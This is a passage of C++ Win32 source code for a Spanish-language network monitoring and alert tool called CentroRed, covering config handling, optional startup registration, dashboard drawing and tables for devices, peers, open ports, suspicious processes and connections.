// =====================================================================
//  CentroRed - Centro de monitoreo de red y alertas
//  Quién me habla, dispositivos de la red, puertos que se abren,
//  procesos raros y notificaciones de Windows.
//  Created by @tio.sistemas (TikTok)
// =====================================================================
#include "comun.h"
#include "ui_oscuro.h"
#include "tabla.h"
#include "vigia.h"
#include <windowsx.h>

enum { T_ALERT, T_PEER, T_DEV, T_PORT, T_PROC, T_CONN };
enum {
    IDC_CAP = 100, IDC_SWEEP, IDC_PAUSE, IDC_IGNORED, IDC_EXPORT, IDC_NOTIFY, IDC_MINSEV, IDC_TRAYCHK, IDC_HELPBTN,
    IDC_SEARCH, IDC_DASH, IDC_TAB, IDC_DETAIL, IDC_STATUS, IDC_LIST0 = 200
};
enum {
    IDM_COPY = 300, IDM_COPYIP, IDM_IGN_IP, IDM_IGN_PROC, IDM_IGN_KEY, IDM_IGN_TYPE, IDM_OPENLOC, IDM_KILL, IDM_WHOIS,
    IDM_T_OPEN, IDM_T_TEST, IDM_T_STARTUP, IDM_T_MUTE, IDM_T_EXIT, IDM_CLEARALERTS
};
enum { TIMER_ENGINE = 1, TIMER_UI, TIMER_NOTIFY, TIMER_SEARCH };
static const UINT WM_TRAY = WM_APP + 1;

static HWND g_hCap, g_hSweep, g_hPause, g_hIgnored, g_hExport, g_hNotify, g_hMinSev, g_hTrayChk, g_hHelp;
static HWND g_hSearch, g_hDash, g_hTab, g_hDetail, g_hStatus;
static HFONT g_hFontBig, g_hFontMono;
static int g_tab = 0;
static NOTIFYICONDATAW g_nid = {};
static bool g_trayOk = false, g_mute = false, g_startTray = false;
static std::vector<Alert> g_notifyQ;
static uint64_t g_lastBalloon = 0, g_balloonAlert = 0;
static size_t g_seenAlerts = 0;   // para el contador "sin leer"
static std::wstring g_msg;

// ---------------------------------------------------------------------
//  Configuración
// ---------------------------------------------------------------------
static int g_cfgNotify = 1, g_cfgMinSev = SEV_LOW, g_cfgTray = 1;
static void LoadConfig() {
    for (auto& l : SplitLines(ReadTextFile(DataDir() + L"\\config.txt"))) {
        size_t e = l.find(L'=');
        if (e == std::wstring::npos) continue;
        std::wstring k = TrimSpaces(l.substr(0, e)); int v = _wtoi(l.c_str() + e + 1);
        if (k == L"notificar") g_cfgNotify = v;
        else if (k == L"nivel") g_cfgMinSev = std::max(0, std::min(3, v));
        else if (k == L"bandeja") g_cfgTray = v;
        else if (k == L"trafico_mb") g_hotLimit = std::max(1, v) * 1024.0 * 1024.0;
        else if (k == L"proceso_puntaje") g_procAlertMin = std::max(1, v);
    }
}
static void SaveConfig() {
    WriteFileUtf8(DataDir() + L"\\config.txt", Fmt(L"notificar=%d\nnivel=%d\nbandeja=%d\ntrafico_mb=%d\nproceso_puntaje=%d\n", g_cfgNotify, g_cfgMinSev, g_cfgTray,
                                                   (int)(g_hotLimit / 1048576), g_procAlertMin));
}
static const wchar_t* kRunKey = L"Software\\Microsoft\\Windows\\CurrentVersion\\Run";
static bool StartupOn() {
    HKEY k;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, kRunKey, 0, KEY_READ, &k) != ERROR_SUCCESS) return false;
    bool on = RegQueryValueExW(k, L"CentroRed", nullptr, nullptr, nullptr, nullptr) == ERROR_SUCCESS;
    RegCloseKey(k);
    return on;
}
static void SetStartup(bool on) {
    HKEY k;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, kRunKey, 0, KEY_SET_VALUE, &k) != ERROR_SUCCESS) return;
    if (on) {
        wchar_t exe[MAX_PATH];
        GetModuleFileNameW(nullptr, exe, MAX_PATH);
        std::wstring v = L"\"" + std::wstring(exe) + L"\" /tray";
        RegSetValueExW(k, L"CentroRed", 0, REG_SZ, (const BYTE*)v.c_str(), (DWORD)((v.size() + 1) * 2));
    } else RegDeleteValueW(k, L"CentroRed");
    RegCloseKey(k);
}

// ---------------------------------------------------------------------
//  Dibujo
// ---------------------------------------------------------------------
static void FillAlpha(HDC dc, const RECT& r, COLORREF c, BYTE a) {
    int w = r.right - r.left, h = r.bottom - r.top;
    if (w <= 0 || h <= 0) return;
    BITMAPINFO bi = {};
    bi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bi.bmiHeader.biWidth = 1;
    bi.bmiHeader.biHeight = 1;
    bi.bmiHeader.biPlanes = 1;
    bi.bmiHeader.biBitCount = 32;
    void* bits = nullptr;
    HBITMAP b = CreateDIBSection(dc, &bi, DIB_RGB_COLORS, &bits, nullptr, 0);
    if (!b) return;
    *(DWORD*)bits = ((DWORD)GetRValue(c) << 16) | ((DWORD)GetGValue(c) << 8) | GetBValue(c);
    HDC m = CreateCompatibleDC(dc);
    HGDIOBJ o = SelectObject(m, b);
    BLENDFUNCTION bf = { AC_SRC_OVER, 0, a, 0 };
    AlphaBlend(dc, r.left, r.top, w, h, m, 0, 0, 1, 1, bf);
    SelectObject(m, o);
    DeleteDC(m);
    DeleteObject(b);
}
static void FillSolid(HDC dc, const RECT& r, COLORREF c) { HBRUSH b = CreateSolidBrush(c); FillRect(dc, &r, b); DeleteObject(b); }
static void Frame(HDC dc, const RECT& r, COLORREF c) { HBRUSH b = CreateSolidBrush(c); FrameRect(dc, &r, b); DeleteObject(b); }
static int TextAt(HDC dc, int x, int y, const std::wstring& s, COLORREF col, HFONT f) {
    SelectObject(dc, f);
    SetTextColor(dc, col);
    TextOutW(dc, x, y, s.c_str(), (int)s.size());
    SIZE sz = {};
    GetTextExtentPoint32W(dc, s.c_str(), (int)s.size(), &sz);
    return sz.cx;
}
static int FontH(HDC dc, HFONT f) { SelectObject(dc, f); TEXTMETRICW tm = {}; GetTextMetricsW(dc, &tm); return tm.tmHeight; }
static void TextIn(HDC dc, RECT r, const std::wstring& s, COLORREF col, HFONT f, UINT fmt = DT_LEFT) {
    SelectObject(dc, f);
    SetTextColor(dc, col);
    DrawTextW(dc, s.c_str(), -1, &r, fmt | DT_SINGLELINE | DT_VCENTER | DT_END_ELLIPSIS | DT_NOPREFIX);
}
static void Series(HDC dc, RECT r, const std::deque<double>& a, double maxV, COLORREF ca, COLORREF fill) {
    int n = (int)a.size();
    std::vector<POINT> pa(n + 2);
    for (int i = 0; i < n; ++i)
        pa[i] = { r.left + (int)((double)(r.right - r.left - 1) * i / std::max(1, n - 1)), r.bottom - 1 - (int)((r.bottom - r.top - 2) * std::min(1.0, a[i] / maxV)) };
    pa[n] = { r.right - 1, r.bottom - 1 };
    pa[n + 1] = { r.left, r.bottom - 1 };
    if (fill != CLR_NONE) {
        HBRUSH fb = CreateSolidBrush(fill);
        HGDIOBJ ob = SelectObject(dc, fb);
        HGDIOBJ op = SelectObject(dc, GetStockObject(NULL_PEN));
        Polygon(dc, pa.data(), n + 2);
        SelectObject(dc, ob);
        SelectObject(dc, op);
        DeleteObject(fb);
    }
    HPEN pA = CreatePen(PS_SOLID, std::max(1, S(2)), ca);
    HGDIOBJ op = SelectObject(dc, pA);
    Polyline(dc, pa.data(), n);
    SelectObject(dc, op);
    DeleteObject(pA);
}
static RECT Card(HDC dc, const RECT& r, const std::wstring& title, COLORREF tcol) {
    FillAlpha(dc, r, RGB(10, 12, 18), 215);
    Frame(dc, r, RGB(52, 60, 78));
    RECT accent = { r.left, r.top, r.left + S(3), r.bottom };
    FillSolid(dc, accent, tcol);
    TextAt(dc, r.left + S(12), r.top + S(7), title, tcol, g_hFontBold);
    return { r.left + S(12), r.top + S(7) + FontH(dc, g_hFontBold) + S(2), r.right - S(10), r.bottom - S(6) };
}
static LRESULT BufferedProc(HWND h, UINT msg, WPARAM wp, LPARAM lp, void (*paint)(HDC, int, int)) {
    if (msg == WM_ERASEBKGND) return 1;
    if (msg == WM_PAINT) {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(h, &ps);
        RECT rc;
        GetClientRect(h, &rc);
        if (rc.right > 0 && rc.bottom > 0) {
            HDC dc = CreateCompatibleDC(hdc);
            HBITMAP bmp = CreateCompatibleBitmap(hdc, rc.right, rc.bottom);
            HGDIOBJ ob = SelectObject(dc, bmp);
            HGDIOBJ of = SelectObject(dc, g_hFont);
            SetBkMode(dc, TRANSPARENT);
            paint(dc, rc.right, rc.bottom);
            BitBlt(hdc, 0, 0, rc.right, rc.bottom, dc, 0, 0, SRCCOPY);
            SelectObject(dc, of);
            SelectObject(dc, ob);
            DeleteObject(bmp);
            DeleteDC(dc);
        }
        EndPaint(h, &ps);
        return 0;
    }
    if (msg == WM_LBUTTONUP) {   // clic en una tarjeta = ir a su pestaña
        RECT rc;
        GetClientRect(h, &rc);
        int x = GET_X_LPARAM(lp), card = x * 5 / std::max(1, (int)rc.right);
        static const int go[5] = { T_CONN, T_DEV, T_PEER, T_ALERT, T_PEER };
        SendMessageW(GetParent(h), WM_APP + 2, go[std::max(0, std::min(4, card))], 0);
        return 0;
    }
    return DefWindowProcW(h, msg, wp, lp);
}
static COLORREF SevColor(int s) { return s == SEV_HIGH ? K_RED : s == SEV_MED ? K_ORANGE : s == SEV_LOW ? K_YELLOW : K_TEXT2; }

static void PaintDash(HDC dc, int W, int H) {
    FillSolid(dc, { 0, 0, W, H }, K_BG);
    HBITMAP wall = WallFor(dc, W, H);
    if (wall) {
        HDC m = CreateCompatibleDC(dc);
        HGDIOBJ o = SelectObject(m, wall);
        BitBlt(dc, 0, 0, W, H, m, 0, 0, SRCCOPY);
        SelectObject(m, o);
        DeleteDC(m);
    }
    int gap = S(8), cw = (W - 4 * gap) / 5;
    RECT rc[5];
    for (int i = 0; i < 5; ++i) rc[i] = { i * (cw + gap), 0, i == 4 ? W : i * (cw + gap) + cw, H };
    int lh = S(17);

    // 1) Mi red
    RECT in = Card(dc, rc[0], L"MI RED", K_CYAN);
    int x = in.left, y = in.top;
    TextAt(dc, x, y - S(2), g_net.ok ? Ip4(g_net.ip) : L"sin red", K_CYAN, g_hFontBig);
    y += FontH(dc, g_hFontBig) - S(2);
    TextIn(dc, { x, y, in.right, y + lh }, g_net.ok ? Fmt(L"Router %s  \u00b7  /%d", Ip4(g_net.gw).c_str(), g_net.prefix) : L"", K_TEXT2, g_hFontSmall);
    y += lh;
    TextIn(dc, { x, y, in.right, y + lh }, g_net.ifName, K_DIM, g_hFontSmall);
    y += lh;
    if (g_paused) TextIn(dc, { x, y, in.right, y + lh }, L"\u23F8 vigilancia en pausa", K_YELLOW, g_hFontSmall);
    else if (g_capOn) TextIn(dc, { x, y, in.right, y + lh }, Fmt(L"\u25CF capturando (%d sockets)", g_capSockets), K_GREEN, g_hFontSmall);
    else TextIn(dc, { x, y, in.right, y + lh }, g_elevated ? L"\u25CB captura apagada" : L"\u25CB sin captura: falta admin", K_ORANGE, g_hFontSmall);

    // 2) Dispositivos
    int online = 0, total = 0, nuevos = 0;
    for (auto& kv : g_devs) { ++total; if (kv.second.online) ++online; if (kv.second.isNew) ++nuevos; }
    in = Card(dc, rc[1], L"DISPOSITIVOS EN LA RED", K_GREEN);
    x = in.left; y = in.top;
    int w = TextAt(dc, x, y - S(2), std::to_wstring(online), K_GREEN, g_hFontBig);
    TextAt(dc, x + w + S(8), y + S(10), L"en l\u00ednea", K_TEXT2, g_hFontSmall);
    y += FontH(dc, g_hFontBig) - S(2);
    TextIn(dc, { x, y, in.right, y + lh }, Fmt(L"%d vistos  \u00b7  %d conocidos", total, (int)g_knownMacs.size()), K_TEXT2, g_hFontSmall);
    y += lh;
    TextIn(dc, { x, y, in.right, y + lh }, nuevos ? Fmt(L"\u26A0 %d NUEVO(S) desde que abriste", nuevos) : L"ninguno nuevo", nuevos ? K_ORANGE : K_DIM, g_hFontSmall);
    y += lh;
    if (g_sweeping) TextIn(dc, { x, y, in.right, y + lh }, Fmt(L"barriendo la red\u2026 %d%%", g_sweepTotal ? g_sweepDone * 100 / g_sweepTotal : 0), K_CYAN, g_hFontSmall);

    // 3) Tráfico
    in = Card(dc, rc[2], L"TR\u00c1FICO", K_BLUE);
    TextIn(dc, { in.left + S(70), rc[2].top + S(4), in.right, rc[2].top + S(24) }, L"\u25BC " + FormatRate(g_rIn) + L"   \u25B2 " + FormatRate(g_rOut), K_TEXT, g_hFontSmall, DT_RIGHT);
    RECT g = { in.left, in.top + S(2), in.right, in.bottom };
    if (g.right - g.left > 20 && g.bottom - g.top > 12) {
        FillAlpha(dc, g, RGB(6, 8, 12), 170);
        double mx = 4096;
        for (double v : g_hIn) mx = std::max(mx, v);
        for (double v : g_hOut) mx = std::max(mx, v);
        Series(dc, g, g_hIn, mx * 1.1, K_GREEN, RGB(22, 70, 46));
        Series(dc, g, g_hOut, mx * 1.1, K_ACCENT, CLR_NONE);
        Frame(dc, g, RGB(44, 52, 66));
    }

    // 4) Alertas
    int cnt[4] = {};
    uint64_t now = NowFt();
    for (auto& a : g_alerts) if (now - a.ft < 24ull * 3600 * FT_SEC) cnt[a.sev]++;
    int unread = (int)(g_alerts.size() - std::min(g_alerts.size(), g_seenAlerts));
    COLORREF ac = cnt[SEV_HIGH] ? K_RED : cnt[SEV_MED] ? K_ORANGE : K_YELLOW;
    in = Card(dc, rc[3], L"ALERTAS (24 h)", ac);
    x = in.left; y = in.top;
    w = TextAt(dc, x, y - S(2), std::to_wstring(cnt[0] + cnt[1] + cnt[2] + cnt[3]), ac, g_hFontBig);
    if (unread) TextAt(dc, x + w + S(8), y + S(10), Fmt(L"%d sin ver", unread), K_TEXT, g_hFontSmall);
    y += FontH(dc, g_hFontBig) - S(2);
    int xx = x;
    xx += TextAt(dc, xx, y, Fmt(L"ALTA %d   ", cnt[SEV_HIGH]), K_RED, g_hFontSmall);
    xx += TextAt(dc, xx, y, Fmt(L"Media %d   ", cnt[SEV_MED]), K_ORANGE, g_hFontSmall);
    TextAt(dc, xx, y, Fmt(L"Baja %d", cnt[SEV_LOW]), K_YELLOW, g_hFontSmall);
    y += lh;
    if (!g_alerts.empty()) {
        const Alert& a = g_alerts.back();
        TextIn(dc, { x, y, in.right, y + lh }, TimeOf(a.ft) + L"  " + a.title, SevColor(a.sev), g_hFontSmall);
        y += lh;
        if (g_alerts.size() > 1) { const Alert& b = g_alerts[g_alerts.size() - 2]; TextIn(dc, { x, y, in.right, y + lh }, TimeOf(b.ft) + L"  " + b.title, SevColor(b.sev), g_hFontSmall); }
    } else TextIn(dc, { x, y, in.right, y + lh }, L"todo tranquilo \u2714", K_GREEN, g_hFontSmall);

    // 5) Quién me habla más
    in = Card(dc, rc[4], g_capOn ? L"QUI\u00c9N ME HABLA M\u00c1S" : L"CONEXIONES POR IP", K_ACCENT);
    std::vector<std::pair<double, const Peer*>> top;
    for (auto& kv : g_peers) {
        double v = g_capOn ? (double)(kv.second.bIn + kv.second.bOut) : (double)kv.second.activeConns;
        if (v > 0) top.push_back({ v, &kv.second });
    }
    std::sort(top.begin(), top.end(), [](auto& a, auto& b) { return a.first > b.first; });
    int rows = 4, rh = (in.bottom - in.top) / rows;
    double mx = top.empty() ? 1 : top[0].first;
    for (int i = 0; i < rows && i < (int)top.size(); ++i) {
        RECT r = { in.left, in.top + i * rh, in.right, in.top + (i + 1) * rh - S(2) };
        RECT bar = r;
        bar.right = r.left + (int)((r.right - r.left) * top[i].first / mx);
        FillAlpha(dc, bar, top[i].second->lan ? K_CYAN : K_ACCENT, 70);
        RECT tr = { r.left + S(4), r.top, r.right - S(4), r.bottom };
        TextIn(dc, tr, g_capOn ? FormatBytes(top[i].first) : Fmt(L"%d con.", (int)top[i].first), K_TEXT2, g_hFontSmall, DT_RIGHT);
        tr.right -= S(70);
        const Peer* p = top[i].second;
        TextIn(dc, tr, p->name.empty() ? p->ip : p->name, K_TEXT, g_hFontSmall);
    }
    if (top.empty()) TextIn(dc, in, L"(sin datos todav\u00eda)", K_DIM, g_hFontSmall);
}
static LRESULT CALLBACK DashProc(HWND h, UINT m, WPARAM wp, LPARAM lp) { return BufferedProc(h, m, wp, lp, PaintDash); }

// ---------------------------------------------------------------------
//  Tablas
// ---------------------------------------------------------------------
static std::wstring JoinPorts(const std::set<uint16_t>& s, size_t maxN = 10) {
    std::wstring r;
    size_t n = 0;
    for (uint16_t p : s) { if (n++ == maxN) { r += L"\u2026"; break; } if (!r.empty()) r += L" "; r += std::to_wstring(p); }
    return r;
}
static std::wstring JoinSet(const std::set<std::wstring>& s) {
    std::wstring r;
    for (auto& x : s) { if (!r.empty()) r += L", "; r += x; }
    return r;
}
static const wchar_t* TcpState(DWORD s) {
    switch (s) {
    case MIB_TCP_STATE_ESTAB: return L"Conectado"; case MIB_TCP_STATE_SYN_SENT: return L"Conectando\u2026"; case MIB_TCP_STATE_SYN_RCVD: return L"Recibiendo conexi\u00f3n";
    case MIB_TCP_STATE_FIN_WAIT1: case MIB_TCP_STATE_FIN_WAIT2: return L"Cerrando"; case MIB_TCP_STATE_CLOSE_WAIT: return L"Esperando cierre";
    case MIB_TCP_STATE_TIME_WAIT: return L"Cerrada (espera)"; case MIB_TCP_STATE_LAST_ACK: return L"Cerrando"; case MIB_TCP_STATE_CLOSING: return L"Cerrando";
    }
    return L"Otro";
}

static void FillAlerts() {
    Table& t = g_tbl[T_ALERT];
    std::vector<Row> rows;
    rows.reserve(g_alerts.size());
    for (auto& a : g_alerts) {
        RowB b(7);
        COLORREF c = SevColor(a.sev);
        b.v(0, TimeOf(a.ft, true), (double)a.ft, K_TEXT2).v(1, kSevName[a.sev], a.sev, c).s(2, a.cat, c).s(3, a.title, a.sev >= SEV_MED ? c : K_TEXT)
            .v(4, std::to_wstring(a.count), a.count).s(5, a.ip, K_CYAN).s(6, a.path.empty() ? L"" : FileNameOf(a.path));
        b.r.key = std::to_wstring(a.id);
        b.r.bold = a.sev == SEV_HIGH;
        if (a.sev == SEV_HIGH) b.r.bk = RGB(60, 18, 24);
        b.r.extra = L"[" + std::wstring(kSevName[a.sev]) + L"]  " + a.title + L"\r\n" + a.detail +
                    (a.count > 1 ? Fmt(L"\r\nSe repiti\u00f3 %d veces (primera: %s)", a.count, TimeOf(a.first, true).c_str()) : L"");
        b.r.path = a.path;
        b.r.hash = a.key;   // clave de la alerta (para ignorar)
        b.r.pid = a.pid;
        rows.push_back(std::move(b.r));
    }
    SetRows(t, std::move(rows));
}
static void FillPeers() {
    Table& t = g_tbl[T_PEER];
    std::vector<Row> rows;
    uint64_t maxB = 1, now = NowFt();
    for (auto& kv : g_peers) maxB = std::max(maxB, kv.second.bIn + kv.second.bOut);
    for (auto& kv : g_peers) {
        const Peer& p = kv.second;
        if (!g_capOn && p.activeConns == 0 && now - p.last > 600 * FT_SEC) continue;
        RowB b(13);
        bool hot = now - p.last < 5 * FT_SEC;
        b.s(0, p.ip, p.lan ? K_CYAN : K_AQUA).s(1, p.name).s(2, p.lan ? L"Red local" : L"Internet", p.lan ? K_CYAN : K_TEXT2)
            .v(3, FormatBytes((double)p.bIn), (double)p.bIn, K_GREEN).v(4, FormatBytes((double)p.bOut), (double)p.bOut, K_ACCENT)
            .v(5, p.rateIn > 0 ? FormatRate(p.rateIn) : L"", p.rateIn).v(6, p.rateOut > 0 ? FormatRate(p.rateOut) : L"", p.rateOut)
            .v(7, std::to_wstring(p.pIn + p.pOut), (double)(p.pIn + p.pOut)).v(8, std::to_wstring(p.activeConns), p.activeConns)
            .s(9, JoinSet(p.procs)).s(10, JoinPorts(p.rports), K_YELLOW)
            .s(11, p.inPorts.empty() ? L"" : L"\u2192 " + JoinPorts(p.inPorts), p.inPorts.empty() ? CLR_DEF : K_ORANGE)
            .v(12, AgoText(p.last), (double)p.last, hot ? K_GREEN : K_DIM);
        b.b(3, (double)(p.bIn + p.bOut) / maxB);
        b.r.key = p.ip;
        b.r.extra = PeerLabel(p) + (p.lan ? L"   [RED LOCAL]" : L"   [INTERNET]") + L"\r\n" + Fmt(L"Recibido %s (%llu paq.)   Enviado %s (%llu paq.)   Conexiones activas %u\r\n",
                    FormatBytes((double)p.bIn).c_str(), (unsigned long long)p.pIn, FormatBytes((double)p.bOut).c_str(), (unsigned long long)p.pOut, p.activeConns) +
                    L"Programas: " + JoinSet(p.procs) + L"\r\nSus puertos: " + JoinPorts(p.rports, 40) + L"   \u00b7   mis puertos: " + JoinPorts(p.lports, 40) +
                    (p.inPorts.empty() ? L"" : L"\r\n\u26A0 Inici\u00f3 conexiones HACIA esta PC en: " + JoinPorts(p.inPorts, 40) + Fmt(L"  (%u intentos)", p.inboundSyn)) +
                    L"\r\nPrimera vez " + TimeOf(p.first, true) + L"   \u00b7   \u00faltima " + TimeOf(p.last, true);
        if (!p.inPorts.empty()) b.r.bk = RGB(56, 36, 14);
        rows.push_back(std::move(b.r));
    }
    SetRows(t, std::move(rows));
}
static void FillDevs() {
    Table& t = g_tbl[T_DEV];
    std::vector<Row> rows;
    for (auto& kv : g_devs) {
        const Device& d = kv.second;
        RowB b(10);
        std::wstring kind = d.self ? L"Esta PC" : d.gateway ? L"Router" : d.isNew ? L"NUEVO" : L"";
        b.s(0, d.online ? L"\u25CF en l\u00ednea" : L"\u25CB fuera", d.online ? K_GREEN : K_DIM).v(1, Ip4(d.ip), d.ip, K_CYAN).s(2, d.name).s(3, d.vendor, K_TEXT2)
            .s(4, d.hasMac ? MacText(d.mac) : L"", K_DIM).s(5, kind, d.isNew ? K_ORANGE : d.gateway ? K_YELLOW : K_ACCENT)
            .v(6, d.bIn ? FormatBytes((double)d.bIn) : L"", (double)d.bIn, K_GREEN).v(7, d.bOut ? FormatBytes((double)d.bOut) : L"", (double)d.bOut, K_ACCENT)
            .v(8, TimeOf(d.first, true), (double)d.first, K_DIM).v(9, AgoText(d.last), (double)d.last, K_TEXT2);
        b.r.key = Ip4(d.ip);
        if (d.isNew) b.r.bk = RGB(60, 40, 12);
        else if (d.self) b.r.bold = true;
        std::wstring known = d.hasMac && g_knownMacs.count(MacText(d.mac)) ? g_knownMacs[MacText(d.mac)] : L"";
        b.r.extra = DevLabel(d) + L"\r\nMAC " + (d.hasMac ? MacText(d.mac) : L"?") + (d.vendor.empty() ? L"" : L"  \u00b7  " + d.vendor) +
                    (known.empty() ? L"" : L"\r\nConocido desde: " + known) + Fmt(L"\r\nTr\u00e1fico con esta PC: \u25BC %s   \u25B2 %s", FormatBytes((double)d.bIn).c_str(), FormatBytes((double)d.bOut).c_str()) +
                    (d.isNew ? L"\r\n\u26A0 Es la primera vez que aparece en tu red." : L"");
        rows.push_back(std::move(b.r));
    }
    SetRows(t, std::move(rows));
}
static void FillPorts() {
    Table& t = g_tbl[T_PORT];
    std::vector<Row> rows;
    for (auto& kv : g_listens) {
        const Listen& l = kv.second;
        SigInfo sg;
        { std::lock_guard<std::mutex> lk(g_sigMx); auto it = g_sigCache.find(Lower(l.path)); if (it != g_sigCache.end()) sg = it->second; }
        RowB b(10);
        std::wstring svc = PortService(l.proto, l.port);
        bool bad = kBadPorts.count(l.port) != 0;
        b.s(0, l.proto == 6 ? L"TCP" : L"UDP", l.proto == 6 ? K_BLUE : K_MAGENTA).v(1, std::to_wstring(l.port), l.port, bad ? K_RED : K_YELLOW).s(2, l.addr, K_CYAN)
            .s(3, l.exposed ? L"Red (accesible)" : L"Solo esta PC", l.exposed ? K_ORANGE : K_GREEN).s(4, l.proc).v(5, std::to_wstring(l.pid), l.pid, K_DIM).s(6, svc, bad ? K_RED : K_TEXT2)
            .v(7, AgoText(l.since), (double)l.since, l.isNew ? K_ORANGE : K_DIM).s(8, sg.state == 1 ? sg.signer : sg.state == 0 ? L"\u26A0 SIN FIRMA" : L"", sg.state == 0 ? K_RED : K_TEXT2)
            .s(9, l.path, K_DIM);
        b.r.key = kv.first;
        b.r.pid = l.pid;
        b.r.path = l.path;
        if (l.isNew) b.r.bk = K_ROWNEW;
        if (bad) b.r.bk = RGB(60, 18, 24);
        b.r.extra = Fmt(L"%s %u  en %s   ", l.proto == 6 ? L"TCP" : L"UDP", l.port, l.addr.c_str()) + (l.exposed ? L"(otros equipos pueden conectarse)" : L"(solo accesible desde esta PC)") +
                    L"\r\nPrograma: " + l.proc + Fmt(L" (PID %lu)  ", l.pid) + l.path + (svc.empty() ? L"" : L"\r\nServicio: " + svc) +
                    (l.isNew ? L"\r\nSe abri\u00f3 " + AgoText(l.since) + L" (despu\u00e9s de abrir CentroRed)." : L"");
        rows.push_back(std::move(b.r));
    }
    SetRows(t, std::move(rows));
}
static void FillProcs() {
    Table& t = g_tbl[T_PROC];
    std::vector<Row> rows;
    for (auto& kv : g_procs) {
        const ProcInfo& p = kv.second;
        RowB b(9);
        COLORREF rc = p.score >= 6 ? K_RED : p.score >= 4 ? K_ORANGE : p.score >= 2 ? K_YELLOW : K_GREEN;
        std::wstring risk = !p.analyzed ? L"\u2026" : p.score >= 6 ? L"ALTO" : p.score >= 4 ? L"Medio" : p.score >= 2 ? L"Bajo" : L"OK";
        b.v(0, risk + Fmt(L" (%d)", p.score), p.score, rc).s(1, p.name, p.alive ? K_TEXT : K_DIM).v(2, std::to_wstring(p.pid), p.pid, K_DIM).s(3, p.parent, K_TEXT2)
            .s(4, p.sig == 1 ? p.signer : p.sig == 0 ? L"\u26A0 SIN FIRMA" : L"", p.sig == 0 ? K_ORANGE : K_TEXT2).s(5, p.reasons, rc)
            .v(6, p.baseline ? L"(ya estaba)" : TimeOf(p.seen), (double)p.seen, p.baseline ? K_DIM : K_CYAN).s(7, p.path, K_DIM).s(8, p.cmd, K_DIM);
        b.b(0, std::min(1.0, p.score / 8.0));
        b.r.key = std::to_wstring(p.pid) + p.name;
        b.r.pid = p.alive ? p.pid : 0;
        b.r.path = p.path;
        if (!p.alive) b.r.bk = K_ROWGONE;
        else if (p.score >= 4) b.r.bk = RGB(56, 30, 14);
        b.r.extra = p.name + Fmt(L"  (PID %lu, padre %lu ", p.pid, p.ppid) + p.parent + L")" + (p.alive ? L"" : L"  \u2014 YA TERMIN\u00d3") +
                    L"\r\nRuta: " + p.path + L"\r\nComando: " + p.cmd + L"\r\nFirma: " + (p.sig == 1 ? p.signer : p.sig == 0 ? L"NO firmado" : L"no se pudo leer") +
                    (p.reasons.empty() ? L"" : L"\r\nMotivos: " + p.reasons);
        rows.push_back(std::move(b.r));
    }
    SetRows(t, std::move(rows));
}
static void FillConns() {
    Table& t = g_tbl[T_CONN];
    std::vector<Row> rows;
    for (auto& c : g_conns) {
        if (IsLoop(c.ver, c.r)) continue;
        bool zero = true;
        for (int i = 0; i < (c.ver == 4 ? 4 : 16); ++i) if (c.r[i]) zero = false;
        if (zero) continue;
        std::wstring rip = IpText(c.ver, c.r);
        auto pit = g_peers.find(AddrKey(c.ver, c.r));
        std::wstring name = pit != g_peers.end() ? pit->second.name : L"";
        bool lan = IsLanAddr(c.ver, c.r);
        RowB b(8);
        b.s(0, c.proc).v(1, std::to_wstring(c.pid), c.pid, K_DIM).s(2, c.inbound ? L"\u2190 Entrante" : L"\u2192 Saliente", c.inbound ? K_ORANGE : K_TEXT2)
            .s(3, EndpointText(c.ver, c.l, c.lp, true), K_TEXT2).s(4, EndpointText(c.ver, c.r, c.rp, true), lan ? K_CYAN : K_AQUA).s(5, name)
            .s(6, TcpState(c.state), c.state == MIB_TCP_STATE_ESTAB ? K_GREEN : K_DIM).s(7, lan ? L"Red local" : L"Internet", lan ? K_CYAN : K_TEXT2);
        b.r.key = EndpointText(c.ver, c.l, c.lp, true) + EndpointText(c.ver, c.r, c.rp, true);
        b.r.pid = c.pid;
        b.r.path = PidInfo(c.pid).second;
        b.r.extra = c.proc + Fmt(L" (PID %lu)  ", c.pid) + b.r.path + L"\r\n" + EndpointText(c.ver, c.l, c.lp, true) + (c.inbound ? L"  \u2190  " : L"  \u2192  ") +
                    EndpointText(c.ver, c.r, c.rp, true) + (name.empty() ? L"" : L"  (" + name + L")") + L"\r\n" + TcpState(c.state);
        if (c.inbound && c.state == MIB_TCP_STATE_ESTAB) b.r.bk = RGB(56, 36, 14);
        rows.push_back(std::move(b.r));
    }
    SetRows(t, std::move(rows));
}
static void FillTab(int k) {
    switch (k) {
    case T_ALERT: FillAlerts(); break;
    case T_PEER: FillPeers(); break;
    case T_DEV: FillDevs(); break;
    case T_PORT: FillPorts(); break;
    case T_PROC: FillProcs(); break;
    case T_CONN: FillConns(); break;
    }
}

// ---------------------------------------------------------------------
//  Interfaz
// ---------------------------------------------------------------------
static std::wstring GetText(HWND h) {
    int n = GetWindowTextLengthW(h);
    std::wstring s(n + 1, L'\0');
    GetWindowTextW(h, &s[0], n + 1);
    s.resize(n);
    return s;
}
static bool Checked(HWND h) { return SendMessageW(h, BM_GETCHECK, 0, 0) == BST_CHECKED; }
static void UpdateTabTitles() {
    int unread = (int)(g_alerts.size() - std::min(g_alerts.size(), g_seenAlerts));
    int online = 0, nuevos = 0, sus = 0, newPorts = 0;
    for (auto& kv : g_devs) { if (kv.second.online) ++online; if (kv.second.isNew) ++nuevos; }
    for (auto& kv : g_procs) if (kv.second.score >= 3) ++sus;
    for (auto& kv : g_listens) if (kv.second.isNew) ++newPorts;
    std::wstring tt[NTABS] = {
        unread ? Fmt(L"  \U0001F514 Alertas (%d nuevas)  ", unread) : Fmt(L"  \U0001F514 Alertas (%d)  ", (int)g_alerts.size()),
        Fmt(L"  Qui\u00e9n me habla (%d)  ", (int)g_peers.size()),
        nuevos ? Fmt(L"  Dispositivos (%d \u00b7 %d nuevos)  ", online, nuevos) : Fmt(L"  Dispositivos (%d)  ", online),
        newPorts ? Fmt(L"  Puertos abiertos (%d \u00b7 %d nuevos)  ", (int)g_listens.size(), newPorts) : Fmt(L"  Puertos abiertos (%d)  ", (int)g_listens.size()),
        sus ? Fmt(L"  Procesos (%d sospechosos)  ", sus) : Fmt(L"  Procesos (%d)  ", (int)g_procs.size()),
        Fmt(L"  Conexiones (%d)  ", (int)g_conns.size()),
    };
    static std::wstring last[NTABS];
    for (int i = 0; i < NTABS; ++i) {
        if (tt[i] == last[i]) continue;
        last[i] = tt[i];
